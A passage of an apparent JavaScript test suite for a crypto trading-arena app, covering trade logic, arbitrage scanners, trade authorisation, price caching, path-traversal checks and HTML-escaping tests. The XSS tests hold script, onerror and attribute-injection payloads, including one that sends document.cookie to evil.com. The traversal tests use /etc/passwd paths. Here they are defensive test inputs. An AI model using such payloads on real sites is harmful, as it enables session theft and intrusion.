      outcome: "WIN",
      pnl: 25,
      edge: 2,
      model: assignment.model,
      opponentModel: opponent,
      opponentPnl: -10,
    });

    expect(entry.outcome).toBe("WIN");
    expect(TRADE_OLYMPICS.BRACKETS[assignment.bracket].trades).toBe(1);
    expect(TRADE_OLYMPICS.BRACKETS[assignment.bracket].wins).toBe(1);
    expect(TRADE_OLYMPICS.STANDINGS[assignment.model].totalTrades).toBe(1);
    expect(TRADE_OLYMPICS.STANDINGS[assignment.model].elo).toBeGreaterThan(
      beforeElo,
    );
  });
});

describe("Multi-AI Arena Global Weights", () => {
  it("loads ELO model metadata for weighted model selection", () => {
    expect(getModelConfig("gpt-5-turbo").elo).toBe(1400);
    expect(getModelConfig("qwen-72b").elo).toBe(1090);

    const originalRandom = Math.random;
    Math.random = () => 0;
    try {
      expect(MODEL_SELECTION.eloWeighted()).toBe("gpt-5-turbo");
    } finally {
      Math.random = originalRandom;
    }
  });

  it("records model outcomes into arena competition stats", async () => {
    ARENA_COMPETITION.modelStats = {};
    Object.keys(BOT_AI_MODELS).forEach((botId) => delete BOT_AI_MODELS[botId]);

    const originalRandom = Math.random;
    Math.random = () => 0.01;
    try {
      const decision = await callAIModel(
        [
          {
            symbol: "ETH",
            current_price: 2500,
            price_change_percentage_24h: 1,
            total_volume: 1000000000,
          },
        ],
        100,
        42,
      );

      const stats = ARENA_COMPETITION.modelStats[decision.aiModel];
      expect(stats.baseTrades).toBe(1);
      expect(stats.wins).toBe(1);
      expect(stats.eloRating).toBe(getModelConfig(decision.aiModel).elo);
    } finally {
      Math.random = originalRandom;
    }
  });
});

describe("Live-Data Trade Logic Safety & Self-Correction", () => {
  it("resets real-trading session state before each run", async () => {
    await CrucibleRealTrading.init({ startingBalance: 75, enableAILearning: true });
    CrucibleRealTrading.tradeState.wins = 99;
    CrucibleRealTrading.aiState.riskMultiplier = 0.5;
    CrucibleRealTrading.aiState.adjustments.push({ reason: "test" });

    await CrucibleRealTrading.init({ startingBalance: 50, enableAILearning: true });

    expect(CrucibleRealTrading.tradeState.currentBalance).toBe(50);
    expect(CrucibleRealTrading.tradeState.wins).toBe(0);
    expect(CrucibleRealTrading.tradeState.losses).toBe(0);
    expect(CrucibleRealTrading.aiState.riskMultiplier).toBe(1);
    expect(CrucibleRealTrading.aiState.adjustments.length).toBe(0);
  });

  it("tracks bad trades and self-corrects risk exposure", async () => {
    await CrucibleRealTrading.init({ startingBalance: 50, enableAILearning: true });

    const crypto = { symbol: "ETH" };
    const indicators = {
      currentPrice: 2500,
      volatility: 2,
      rsi: 72,
      momentum: -1.2,
      trendStrength: -2,
    };
    const signals = {
      strategy: "MOMENTUM_SHORT",
      direction: "SHORT",
      confidence: 80,
    };

    const originalRandom = Math.random;
    Math.random = () => 0.99; // force stop-loss path
    try {
      for (let i = 0; i < 4; i++) {
        const size = CrucibleRealTrading.calculatePositionSize(indicators, signals);
        await CrucibleRealTrading.executeTrade(crypto, indicators, signals, size);
      }
    } finally {
      Math.random = originalRandom;
    }

    const perf = CrucibleRealTrading.aiState.strategyPerformance.MOMENTUM_SHORT;
    expect(perf.losses).toBe(4);
    expect(perf.consecutiveLosses).toBe(4);
    expect(CrucibleRealTrading.aiState.entryAdaptation).toBeLessThan(1);
    expect(CrucibleRealTrading.aiState.riskMultiplier).toBeLessThan(1);
    expect(CrucibleRealTrading.aiState.adjustments.length).toBeGreaterThan(0);
    expect(CrucibleRealTrading.aiState.adjustments.at(-1).reason).toBe(
      "underperforming_strategy",
    );
  });

  it("keeps drawdown-based position sizing non-negative", async () => {
    await CrucibleRealTrading.init({ startingBalance: 50, enableAILearning: true });
    CrucibleRealTrading.tradeState.maxDrawdownPercent = 40;

    const size = CrucibleRealTrading.calculatePositionSize(
      { volatility: 6 },
      { confidence: 80 },
    );

    expect(size).toBeGreaterThanOrEqual(0);
    expect(size).toBeLessThanOrEqual(CrucibleRealTrading.tradeState.equity * 0.5);
  });

  it("caps live wallet slippage estimates before any order is sent", () => {
    const slippage = calculateSlippage(1000, 25, "PERP SHORT");

    expect(Number(slippage.percent)).toBeLessThanOrEqual(2);
    expect(slippage.method).toBe("PERP SHORT");
  });
});

describe("Cross-Market Arbitrage Dry Run Scanners", () => {
  it("converts odds, removes vig, and finds sports prediction-market edge", () => {
    expect(Number(americanToProbability(-150).toFixed(4))).toBe(0.6);

    const fair = removeVig([
      { name: "Team A", price: -150 },
      { name: "Team B", price: 130 },
    ]);
    const fairTotal = fair.reduce((sum, outcome) => sum + outcome.fairProbability, 0);
    expect(fairTotal).toBeGreaterThan(0.999);
    expect(fairTotal).toBeLessThan(1.001);

    const riskState = createRiskState({ minNetEdge: 0.03, minNetProfitUSD: 1 });
    const opportunities = findSportsPredictionEdges({
      riskState,
      sportsbookEvents: [
        {
          id: "game-1",
          sport_key: "basketball_nba",
          home_team: "Team A",
          away_team: "Team B",
          bookmakers: [
            {
              key: "sharp",
              markets: [
                {
                  key: "h2h",
                  outcomes: [
                    { name: "Team A", price: -160 },
                    { name: "Team B", price: 140 },
                  ],
                },
              ],
            },
          ],
        },
      ],
      predictionMarkets: [
        {
          eventId: "game-1",
          outcome: "Team A",
          yesPrice: 0.54,
          noPrice: 0.47,
          liquidityUSD: 5000,
        },
      ],
      config: { minNetEdge: 0.03, minLiquidityUSD: 1000, maxSizeUSD: 100 },
    });

    expect(opportunities.length).toBe(1);
    expect(opportunities[0].side).toBe("YES");
    expect(opportunities[0].status).toBe("CANDIDATE");
    expect(opportunities[0].netEdge).toBeGreaterThan(0.03);
    expect(opportunities[0].executionMode).toBe("PREFUNDED_USDC");
  });

  it("calculates viable cross-DEX flash-loan arbitrage after all costs", async () => {
    const economics = calculateFlashLoanArb({
      borrowAmountUSD: 10000,
      buyQuote: { amountOut: 5, slippageUSD: 1 },
      sellQuote: { amountOut: 10045, slippageUSD: 1 },
      config: { gasUSD: 3, mevBufferUSD: 2, minNetProfitUSD: 10, minROI: 0.0015 },
    });

    expect(economics.netProfitUSD).toBeGreaterThan(10);
    expect(economics.isViable).toBe(true);

    const quoteProvider = async ({ dex, side, amountIn }) => {
      if (side === "buy") {
        return {
          dex,
          amountOut: amountIn / 2000,
          slippageUSD: 1,
          liquidityUSD: 250000,
          timestamp: 1000,
        };
      }
      return {
        dex,
        amountOut: amountIn * 2009,
        slippageUSD: 1,
        liquidityUSD: 250000,
        timestamp: 1000,
      };
    };

    const opportunities = await scanCrossDexFlashArb({
      quoteProvider,
      tokens: [{ symbol: "USDC" }, { symbol: "WETH" }],
      dexes: ["Uniswap", "Aerodrome"],
      borrowAmountsUSD: [10000],
      riskState: createRiskState({ minNetProfitUSD: 10, minNetEdge: 0.0015, maxTradeSizeUSD: 20000 }),
      config: { gasUSD: 3, mevBufferUSD: 2, minNetProfitUSD: 10, minROI: 0.0015 },
      now: 1000,
    });

    expect(opportunities.length).toBeGreaterThan(0);
    expect(opportunities[0].status).toBe("CANDIDATE");
    expect(opportunities[0].dryRunOnly).toBe(true);
    expect(opportunities[0].executionMode).toBe("FLASH_LOAN");
  });

  it("self-corrects and cools down arbitrage strategies after losses", () => {
    const now = Date.now();
    const riskState = createRiskState({ cooldownMs: 60000 });

    recordOpportunityResult(
      riskState,
      {
        strategy: "CROSS_DEX_FLASH_LOAN_ARB",
        netPnlUSD: -12,
        estimatedSlippageUSD: 1,
        actualSlippageUSD: 2,
      },
      now,
    );
    recordOpportunityResult(
      riskState,
      { strategy: "CROSS_DEX_FLASH_LOAN_ARB", netPnlUSD: -8 },
      now + 1,
    );

    const adjustment = getRiskAdjustment(riskState, "CROSS_DEX_FLASH_LOAN_ARB", now + 2);
    expect(adjustment.blocked).toBe(true);
    expect(adjustment.reasons).toContain("strategy_cooldown");
    expect(adjustment.riskMultiplier).toBeLessThan(1);
    expect(adjustment.minEdgeBump).toBeGreaterThan(0);
  });
});

describe("Performance", () => {
  it("generates IDs and computes indicators quickly", () => {
    const engine = new TradingEngine();
    const prices = Array(500)
      .fill(2500)
      .map((price, index) => price + Math.sin(index) * 50);
    const start = Date.now();

    for (let i = 0; i < 1000; i++) engine.generateId();
    engine.analyzeVolatility(prices);
    for (let i = 0; i < 100; i++) engine.calculatePositionSize(10, 3, 5);

    expect(Date.now() - start).toBeLessThan(150);
  });
});

describe("Path Traversal Protection (proxy.js)", () => {
  const baseDir = __dirname;

  it("allows valid relative file paths inside baseDir", () => {
    expect(isPathSafe(baseDir, "proxy.js")).toBe(true);
    expect(isPathSafe(baseDir, "src/index.js")).toBe(true);
    expect(isPathSafe(baseDir, ".jules/sentinel.md")).toBe(true);
  });

  it("blocks path traversal attempts attempting to exit baseDir", () => {
    expect(isPathSafe(baseDir, "../package.json")).toBe(false);
    expect(isPathSafe(baseDir, "../../etc/passwd")).toBe(false);
    expect(isPathSafe(baseDir, "..")).toBe(false);
  });

  it("blocks absolute paths outside baseDir", () => {
    expect(isPathSafe(baseDir, "/etc/passwd")).toBe(false);
    expect(isPathSafe(baseDir, "/var/log/syslog")).toBe(false);
  });

  it("handles null, undefined, or empty inputs safely", () => {
    expect(isPathSafe(baseDir, null)).toBe(false);
    expect(isPathSafe(baseDir, undefined)).toBe(false);
    expect(isPathSafe(baseDir, "")).toBe(false);
  });
});

// ─────────────────────────────────────────────────────────
// escapeHTML is defined inside index.html as a browser script
// and is not a Node module, so we replicate the implementation
// here to enable unit-testing without a browser environment.
// Keep this definition in sync with index.html:2062-2071.
// ─────────────────────────────────────────────────────────
const escapeHTML = (str) => {
  if (!str) return '';
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#039;');
};

describe("escapeHTML - XSS Prevention (index.html:1304)", () => {
  // ── Falsy / edge input ──────────────────────────────────
  it("returns empty string for null", () => {
    expect(escapeHTML(null)).toBe('');
  });

  it("returns empty string for undefined", () => {
    expect(escapeHTML(undefined)).toBe('');
  });

  it("returns empty string for empty string", () => {
    expect(escapeHTML('')).toBe('');
  });

  it("returns empty string for 0 (falsy number)", () => {
    expect(escapeHTML(0)).toBe('');
  });

  it("returns empty string for false", () => {
    expect(escapeHTML(false)).toBe('');
  });

  // ── Plain / safe input passes through unchanged ─────────
  it("passes plain ASCII text through unchanged", () => {
    expect(escapeHTML('BULL')).toBe('BULL');
  });

  it("passes alphanumeric mode string through unchanged", () => {
    expect(escapeHTML('HIGH_VOL')).toBe('HIGH_VOL');
  });

  // ── Individual character escaping ───────────────────────
  it("escapes & to &amp;", () => {
    expect(escapeHTML('AT&T')).toBe('AT&amp;T');
  });

  it("escapes < to &lt;", () => {
    expect(escapeHTML('a<b')).toBe('a&lt;b');
  });

  it("escapes > to &gt;", () => {
    expect(escapeHTML('a>b')).toBe('a&gt;b');
  });

  it("escapes \" to &quot;", () => {
    expect(escapeHTML('say "hi"')).toBe('say &quot;hi&quot;');
  });

  it("escapes ' to &#039;", () => {
    expect(escapeHTML("it's")).toBe('it&#039;s');
  });

  // ── XSS payloads ────────────────────────────────────────
  it("escapes a basic <script> XSS payload", () => {
    const payload = '<script>alert(1)</script>';
    const result = escapeHTML(payload);
    expect(result).toBe('&lt;script&gt;alert(1)&lt;/script&gt;');
  });

  it("does not contain a raw < after escaping a script tag", () => {
    const result = escapeHTML('<script>alert("xss")</script>');
    expect(result.includes('<')).toBe(false);
  });

  it("escapes attribute-injection payload with double quotes", () => {
    const payload = '" onmouseover="alert(1)';
    const result = escapeHTML(payload);
    expect(result).toBe('&quot; onmouseover=&quot;alert(1)');
  });

  it("escapes attribute-injection payload with single quotes", () => {
    const payload = "' onload='alert(1)";
    const result = escapeHTML(payload);
    expect(result).toBe('&#039; onload=&#039;alert(1)');
  });

  it("escapes img onerror XSS payload", () => {
    const payload = '<img src=x onerror=alert(1)>';
    const result = escapeHTML(payload);
    expect(result).toBe('&lt;img src=x onerror=alert(1)&gt;');
  });

  it("escapes a payload with all five special characters", () => {
    const payload = '<a href="test" onclick=\'alert(1 & 2)\'>';
    const result = escapeHTML(payload);
    expect(result).toBe('&lt;a href=&quot;test&quot; onclick=&#039;alert(1 &amp; 2)&#039;&gt;');
  });

  // ── Non-string input coercion ────────────────────────────
  it("converts a truthy number to its string representation", () => {
    expect(escapeHTML(42)).toBe('42');
  });

  it("converts an object with toString to a string", () => {
    const obj = { toString: () => '<BULL>' };
    expect(escapeHTML(obj)).toBe('&lt;BULL&gt;');
  });

  // ── Regression: results.mode field from showCrucibleResults ──
  it("REGRESSION: results.mode with XSS payload is safe for innerHTML", () => {
    // Simulates the exact scenario fixed by the PR: a user-influenced
    // results.mode reaching the Crucible modal innerHTML template.
    const maliciousMode = '<script>fetch("https://evil.com?c="+document.cookie)</script>';
    const escaped = escapeHTML(maliciousMode);
    // Must not contain any raw angle brackets that would be parsed as tags
    expect(escaped.includes('<')).toBe(false);
    expect(escaped.includes('>')).toBe(false);
    expect(escaped).toContain('&lt;script&gt;');
  });

  it("REGRESSION: benign mode strings are preserved exactly after escaping", () => {
    // Verifies that the fix does not corrupt legitimate mode values
    // such as those returned by simulateCrucibleV2Results.
    const modes = ['BULL', 'BEAR', 'CHOP', 'HIGH_VOL', 'STRESS_1_5X'];
    for (const mode of modes) {
      expect(escapeHTML(mode)).toBe(mode);
    }
  });
});

describe("Trade Authorisation Hardening", () => {
  // Must be set BEFORE server.js is required: the allowlist is read once at
  // module load, which is what makes it impossible for a request handler to
  // widen it at runtime.
  const { ethers } = require("ethers");

  // Throwaway test key. Never holds funds; used only to produce signatures.
  const TRADER_KEY = "0x" + "11".repeat(32);
  const STRANGER_KEY = "0x" + "22".repeat(32);
  const OTHER_KEY = "0x" + "33".repeat(32); // second allowlisted wallet
  const trader = new ethers.Wallet(TRADER_KEY);
  const stranger = new ethers.Wallet(STRANGER_KEY);
  const other = new ethers.Wallet(OTHER_KEY);

  process.env.ALLOWED_TRADERS = `${trader.address},${other.address}`;
  // Short session TTL so the expiry test does not have to wait 15 minutes.
  // Set BEFORE require: the server reads it once at module load.
  process.env.TRADE_SESSION_TTL_MS = "1000";
  const server = require("./server.js");

  const findRoute = (path, method = "get") => {
    const wants = method === "get" ? { get: true } : { [method]: true };
    const r = server.router.stack.find(
      (l) =>
        l.route &&
        l.route.path === path &&
        Object.keys(wants).every((k) => l.route.methods[k]),
    );
    // Fall back to a method-agnostic match for routes registered before the
    // helper learned about methods (call sites that need a verb pass it).
    const found =
      r ||
      server.router.stack.find((l) => l.route && l.route.path === path);
    expect(Boolean(found)).toBe(true);
    return found.route;
  };

  /**
   * The actual route handler, skipping any rate limiter registered in front
   * of it. The session routes are `app.post(path, limiter, handler)`, so the
   * handler is always the LAST layer - resolving by position-independent
   * rule keeps these tests correct if more middleware is ever inserted.
   */
  const findRouteHandler = (path, method = "post") => {
    const route = findRoute(path, method);
    return route.stack[route.stack.length - 1].handle;
  };

  /**
   * Locate the `verifyTradeAuth` guard by NAME, not by stack index.
   *
   * The swap route is registered as:
   *   app.post('/api/wallet/swap', swapRateLimiter, verifyTradeAuth, handleSwapRequest)
   *
   * so the guard is `stack[1]`, not `stack[0]`. Hard-coding the index made every
   * authorisation test call the RATE LIMITER instead, which just calls next() and
   * returns 200 - so the tests "failed" while the security control worked
   * perfectly. Resolving by name keeps them correct if a limiter, CSRF check or
   * helmet layer is ever added in front.
   */
  const findAuthGuard = (path) => {
    const route = findRoute(path);
    const layer = route.stack.find((l) => l.name === "verifyTradeAuth");
    if (!layer) {
      throw new Error(
        `No verifyTradeAuth layer on ${path}. Stack: ` +
          route.stack.map((l) => l.name || "<anonymous>").join(" -> "),
      );
    }
    return layer.handle;
  };

  const mockRes = () => {
    const res = { statusCode: 200, body: null };
    res.status = (c) => { res.statusCode = c; return res; };
    res.json = (d) => { res.body = d; return res; };
    return res;
  };

  const issueNonce = async (address, terms) => {
    const res = mockRes();
    await findRoute("/api/wallet/trade-nonce", "post").stack[0].handle(
      { body: { address, ...terms } }, res, () => {}
    );
    return res;
  };

  const baseTerms = { fromToken: "ETH", toToken: "USDC", amountUSD: 0.5, slippage: 0.005, botId: "b1" };

  /** Fake axios.get for CoinGecko URLs: scenario => { status, body, retryAfter }. */
  const stubAxiosCoinGecko = (scenarios) => {
    const axios = require("axios");
    const original = axios.get;
    axios.get = async (url, opts) => {
      if (typeof url === "string" && url.includes("api.coingecko.com")) {
        const s = scenarios.find((x) => url.includes(x.match || "")) || scenarios[scenarios.length - 1];
        if (!s || s.throwNetwork) {
          const err = new Error(s && s.message ? s.message : "socket hang up");
          err.code = "ECONNRESET";
          throw err;
        }
        if (s.status && s.status !== 200) {
          const err = new Error(`Request failed with status code ${s.status}`);
          err.response = {
            status: s.status,
            data: s.body,
            headers: s.retryAfter != null ? { "retry-after": String(s.retryAfter) } : {},
          };
          throw err;
        }
        return { data: s.body, status: 200, headers: {} };
      }
      return original(url, opts);
    };
    return () => { axios.get = original; };
  };

  const callPrices = async (symbols) => {
    const res = mockRes();
    await findRoute("/api/market/prices", "get").stack[0].handle(
      { query: { symbols } }, res, () => {}
    );
    return res;
  };

  const callBatchPrices = async (ids) => {
    const res = mockRes();
    await findRoute("/api/market/batch-prices", "get").stack[0].handle(
      { query: { ids } }, res, () => {}
    );
    return res;
  };

  it("refuses to issue a nonce to an address that is not allowlisted", async () => {
    // The core fix: before, ANY address could self-authorise.
    const res = await issueNonce(stranger.address, baseTerms);
    expect(res.statusCode).toBe(403);
    expect(res.body.success).toBe(false);
  });

  it("issues a nonce to an allowlisted trader", async () => {
    const res = await issueNonce(trader.address, baseTerms);
    expect(res.statusCode).toBe(200);
    expect(res.body.success).toBe(true);
    expect(res.body.nonce).toMatch(/^0x[0-9a-f]{32}$/);
  });

  it("REGRESSION: a signature for a small trade cannot be used to submit a large one", async () => {
    // The signature covers only the address, nonce and payload hash. Without
    // the hash comparison an attacker signs for $0.50 and submits $10,000.
    const issued = await issueNonce(trader.address, baseTerms);
    const signature = await trader.signMessage(issued.body.message);

    const guard = findAuthGuard("/api/wallet/swap");
    const res = mockRes();
    await guard({
      body: { ...baseTerms, amountUSD: 10000, traderAddress: trader.address, nonce: issued.body.nonce, signature },
      get: () => undefined, headers: {},
    }, res, () => {});

    expect(res.statusCode).toBe(401);
    expect(res.body.error).toMatch(/do not match/i);
  });

  it("REGRESSION: tampering with the token pair invalidates the authorisation", async () => {
    const issued = await issueNonce(trader.address, baseTerms);
    const signature = await trader.signMessage(issued.body.message);

    const guard = findAuthGuard("/api/wallet/swap");
    const res = mockRes();
    await guard({
      body: { ...baseTerms, fromToken: "WETH", traderAddress: trader.address, nonce: issued.body.nonce, signature },
      get: () => undefined, headers: {},
    }, res, () => {});

    expect(res.statusCode).toBe(401);
  });

  it("rejects a replayed authorisation", async () => {
    const issued = await issueNonce(trader.address, baseTerms);
    const signature = await trader.signMessage(issued.body.message);
    const body = { ...baseTerms, traderAddress: trader.address, nonce: issued.body.nonce, signature };

    const guard = findAuthGuard("/api/wallet/swap");
    const first = mockRes();
    let passed = false;
    await guard({ body: { ...body }, get: () => undefined, headers: {} }, first, () => { passed = true; });
    expect(passed).toBe(true);
    expect(first.statusCode).toBe(200);

    // Same nonce, same signature, second time.
    const second = mockRes();
    await guard({ body: { ...body }, get: () => undefined, headers: {} }, second, () => {});
    expect(second.statusCode).toBe(401);
    expect(second.body.error).toMatch(/already-used|unknown/i);
  });

  it("rejects a signature made by someone other than the claimed trader", async () => {
    const issued = await issueNonce(trader.address, baseTerms);
    // Stranger signs the allowlisted trader's message.
    const forged = await stranger.signMessage(issued.body.message);

    const guard = findAuthGuard("/api/wallet/swap");
    const res = mockRes();
    await guard({
      body: { ...baseTerms, traderAddress: trader.address, nonce: issued.body.nonce, signature: forged },
      get: () => undefined, headers: {},
    }, res, () => {});

    expect(res.statusCode).toBe(401);
  });

  it("rejects an allowlisted but unauthorised caller at the swap route", async () => {
    const issued = await issueNonce(stranger.address, baseTerms);
    expect(issued.statusCode).toBe(403);

    // Even with a well-formed self-signed authorisation, the swap route must
    // refuse: the allowlist is enforced there too, not only at nonce issue.
    const signature = await stranger.signMessage(
      "Trade Arena trade authorisation\n\nAddress: " + stranger.address
    );
    const guard = findAuthGuard("/api/wallet/swap");
    const res = mockRes();
    await guard({
      body: { ...baseTerms, traderAddress: stranger.address, nonce: "0x" + "ff".repeat(16), signature },
      get: () => undefined, headers: {},
    }, res, () => {});

    expect(res.statusCode).toBe(403);
  });

  it("REGRESSION: verifies a signature when the address case differs between issue and submit", async () => {
    // MetaMask hands the page a LOWERCASE address (eth_accounts), but the
    // nonce response and swap request carry the checksummed form. The signed
    // message and the verified message must be identical regardless of which
    // case arrived, or every trade dies with "Signature does not match".
    const issued = await issueNonce(trader.address.toLowerCase(), baseTerms);
    expect(issued.statusCode).toBe(200);
    const signature = await trader.signMessage(issued.body.message);

    const guard = findAuthGuard("/api/wallet/swap");
    const res = mockRes();
    let passed = false;
    await guard(
      {
        body: { ...baseTerms, traderAddress: trader.address, nonce: issued.body.nonce, signature },
        get: () => undefined, headers: {},
      },
      res,
      () => { passed = true; },
    );

    expect(passed).toBe(true);
    expect(res.statusCode).toBe(200);
  });

  it("REGRESSION: verifies a signature when the checksummed address is submitted lowercase", async () => {
    // The mirror image of the previous test, so neither direction of the
    // case mismatch can regress independently.
    const issued = await issueNonce(trader.address, baseTerms);
    const signature = await trader.signMessage(issued.body.message);

    const guard = findAuthGuard("/api/wallet/swap");
    const res = mockRes();
    let passed = false;
    await guard(
      {
        body: { ...baseTerms, traderAddress: trader.address.toLowerCase(), nonce: issued.body.nonce, signature },
        get: () => undefined, headers: {},
      },
      res,
      () => { passed = true; },
    );

    expect(passed).toBe(true);
  });

  // ── Trading sessions ──────────────────────────────────────────────

  const requestSessionChallenge = async (address) => {
    const res = mockRes();
    await findRouteHandler("/api/wallet/trade-session/challenge")(
      { body: { address } }, res, () => {},
    );
    return res;
  };

  const redeemSession = async (body) => {
    const res = mockRes();
    // NOTE: the handler reads req.body - the mock request must wrap it.
    await findRouteHandler("/api/wallet/trade-session")({ body }, res, () => {});
    return res;
  };

  /** Full happy path: challenge -> sign -> redeem. Returns both responses. */
  const startSession = async (wallet) => {
    const ch = await requestSessionChallenge(wallet.address.toLowerCase());
    expect(ch.statusCode).toBe(200);
    const signature = await wallet.signMessage(ch.body.message);
    const sv = await redeemSession({
      address: wallet.address.toLowerCase(),
      nonce: ch.body.nonce,
      signature,
    });
    return { challenge: ch, session: sv };
  };

  const guardWithSession = async (sessionToken, traderAddress) => {
    const guard = findAuthGuard("/api/wallet/swap");
    const res = mockRes();
    let passed = false;
    await guard(
      {
        body: { ...baseTerms, traderAddress, sessionToken },
        get: () => undefined, headers: {},
      },
      res,
      () => { passed = true; },
    );
    return { res, passed };
  };

  it("refuses to issue a session challenge to an address that is not allowlisted", async () => {
    const ch = await requestSessionChallenge(stranger.address);
    expect(ch.statusCode).toBe(403);
    expect(ch.body.success).toBe(false);
    expect(ch.body.nonce).toBeUndefined();
  });

  it("mints a session token from one signature", async () => {
    const { session } = await startSession(trader);
    expect(session.statusCode).toBe(200);
    expect(typeof session.body.token).toBe("string");
    expect(session.body.token.length).toBe(64); // 32 random bytes, hex
    expect(session.body.address).toBe(trader.address);
    expect(Date.parse(session.body.expiresAt)).toBeGreaterThan(Date.now());
  });

  it("lets a session token authorise a swap without a per-trade signature", async () => {
    const { session } = await startSession(trader);
    const { res, passed } = await guardWithSession(session.body.token, trader.address);
    expect(passed).toBe(true);
    expect(res.statusCode).toBe(200);
  });

  it("rejects a session token presented for a different allowlisted address", async () => {
    // Token belongs to `trader`; `other` is also allowlisted, so this must
    // fail on the token-address binding, not on the allowlist.
    const { session } = await startSession(trader);
    const { res, passed } = await guardWithSession(session.body.token, other.address);
    expect(passed).toBe(false);
    expect(res.statusCode).toBe(401);
  });

  it("rejects a session challenge that is not signed by the claimed wallet", async () => {
    const ch = await requestSessionChallenge(trader.address);
    const forged = await stranger.signMessage(ch.body.message);
    const sv = await redeemSession({
      address: trader.address,
      nonce: ch.body.nonce,
      signature: forged,
    });
    expect(sv.statusCode).toBe(401);
    expect(sv.body.success).toBe(false);
  });

  it("rejects a replayed session challenge", async () => {
    const ch = await requestSessionChallenge(trader.address);
    const signature = await trader.signMessage(ch.body.message);
    const body = { address: trader.address, nonce: ch.body.nonce, signature };

    const first = await redeemSession({ ...body });
    expect(first.statusCode).toBe(200);

    const second = await redeemSession({ ...body });
    expect(second.statusCode).toBe(401);
  });

  it("expires a session token after its TTL", async () => {
    // The suite set TRADE_SESSION_TTL_MS=1000 before requiring the server.
    const { session } = await startSession(trader);
    expect(session.statusCode).toBe(200);
    await new Promise((r) => setTimeout(r, 1100));

    const { res, passed } = await guardWithSession(session.body.token, trader.address);
    expect(passed).toBe(false);
    expect(res.statusCode).toBe(401);
    expect(res.body.sessionExpired).toBe(true);
  });

  it("revokes a session token via DELETE", async () => {
    const { session } = await startSession(trader);
    const before = await guardWithSession(session.body.token, trader.address);
    expect(before.passed).toBe(true);

    const del = mockRes();
    await findRouteHandler("/api/wallet/trade-session", "delete")(
      { body: { token: session.body.token } }, del, () => {},
    );
    expect(del.statusCode).toBe(200);
    expect(del.body.success).toBe(true);

    const after = await guardWithSession(session.body.token, trader.address);
    expect(after.passed).toBe(false);
    expect(after.res.statusCode).toBe(401);
  });

  // ── Price resilience (2026-10 incident) ───────────────────────────
  //
  // Every price read used to hit CoinGecko uncached and unauthenticated, so
  // the ticker + wallet sync 429'd for hours and the app valued every
  // non-stable at $0 - which dragged the trading balance to the $50
  // default. These tests pin the fix: shared 5-min cache, single combined
  // refresh, honoured retry-after, stale fallback instead of 502/empty, and
  // degraded responses rather than dropped coins.
  //
  // CoinGecko ids are unique per test (FAKE-*) so one test's cache entries
  // never satisfy another's - no cross-test contamination.

  it("bulk batch-prices serves a degrading response instead of dropping coins", async () => {
    // ethereum healthy, FAKE-B monitored nowhere else in the suite.
    const restore = stubAxiosCoinGecko([
      { match: "ids=FAKE-B", status: 500, body: {} },
      { status: 200, body: { ethereum: { usd: 3200 } } },
    ]);
    try {
      const res = mockRes();
      await findRoute("/api/market/batch-prices").stack[0].handle(
        { query: { ids: "ethereum,FAKE-B" } }, res, () => {}
      );
      expect(res.statusCode).toBe(200);
      expect(typeof res.body.ethereum?.usd).toBe("number");
      expect((res.body.missing || []).includes("FAKE-B")).toBe(true);
    } finally {
      restore();
    }
  });

  it("never answers both price endpoints with zero on a total CoinGecko outage", async () => {
    // Fire ONE successful combined call to seed the shared cache, then take
    // CoinGecko down entirely: both endpoints must keep serving the stale
    // values (200) instead of an empty/502 response that values the wallet
    // at $0.
    const restore = stubAxiosCoinGecko([
      { status: 200, body: { ethereum: { usd: 3200 }, "usd-coin": { usd: 1 } } },
    ]);
    try {
      const prime = mockRes();
      await findRoute("/api/market/batch-prices").stack[0].handle(
        { query: { ids: "ethereum,usd-coin" } }, prime, () => {}
      );
      expect(prime.statusCode).toBe(200);
    } finally {
      restore();
    }

    const down = stubAxiosCoinGecko([{ throwNetwork: true, message: "socket hang up" }]);
    try {
      const b = mockRes();
      await findRoute("/api/market/batch-prices").stack[0].handle(
        { query: { ids: "ethereum,usd-coin" } }, b, () => {}
      );
      expect(b.statusCode).toBe(200);
      expect(b.body.ethereum.usd).toBe(3200);
      expect(b.body["usd-coin"].usd).toBe(1);

      const p = mockRes();
      await findRoute("/api/market/prices").stack[0].handle(
        { query: { symbols: "WETH" } }, p, () => {}
      );
      expect(p.statusCode).toBe(200);
      expect(p.body.prices.WETH).toBe(3200);
    } finally {
      down();
    }
  });

  it("honours CoinGecko's Retry-After instead of bursting through a 429", async () => {
    // First call 429s with Retry-After: 0 (wait 60s by default)... too slow
    // for a test, so emulate the retry path with retryAfter: 0? A zero wait
    // resolves immediately - the point here is the SINGLE retry recovers the
    // request instead of returning 502. Sequence: 429 once, then success.
    let calls = 0;
    const axios = require("axios");
    const original = axios.get;
    axios.get = async (url) => {
      if (typeof url === "string" && url.includes("FAKE-RETRY")) {
        calls += 1;
        if (calls === 1) {
          const err = new Error("Request failed with status code 429");
          err.response = { status: 429, data: {}, headers: { "retry-after": "0" } };
          throw err;
        }
        return { data: { "FAKE-RETRY": { usd: 7 } }, status: 200, headers: {} };
      }
      return original(url);
    };
    try {
      const res = mockRes();
      await findRoute("/api/market/batch-prices").stack[0].handle(
        { query: { ids: "FAKE-RETRY" } }, res, () => {}
      );
      expect(res.statusCode).toBe(200);
      expect(res.body["FAKE-RETRY"].usd).toBe(7);
      expect(calls).toBe(2); // one attempt + exactly one retry
    } finally {
      axios.get = original;
    }
  });
});

describe("Portfolio Accounting", () => {
  const {
    buildLedger, PortfolioLedger, COST_BASIS_METHODS,
    toBaseUnits, fromBaseUnits, usdToFixed, fixedToUsd
  } = require("./services/portfolio-accounting.js");

  const T1 = "2026-01-01T00:00:00.000Z";
  const T2 = "2026-06-01T00:00:00.000Z";
  const T3 = "2026-09-01T00:00:00.000Z";

  // Buy 1 WBTC for $60,000, buy 1 more for $40,000, sell both for $140,000.
  // Gross P&L is $40,000 and gas is $15, so realised must be $39,985.
  const roundTrip = [
    { agentId: "b1", symbol: "USDC/WBTC", timestamp: T1, details: { fromToken: "USDC", toToken: "WBTC", fromAmount: "60000", toAmount: "1.0", fromUsd: 60000, toUsd: 60000, gasUsd: 5 } },
    { agentId: "b1", symbol: "USDC/WBTC", timestamp: T2, details: { fromToken: "USDC", toToken: "WBTC", fromAmount: "40000", toAmount: "1.0", fromUsd: 40000, toUsd: 40000, gasUsd: 5 } },
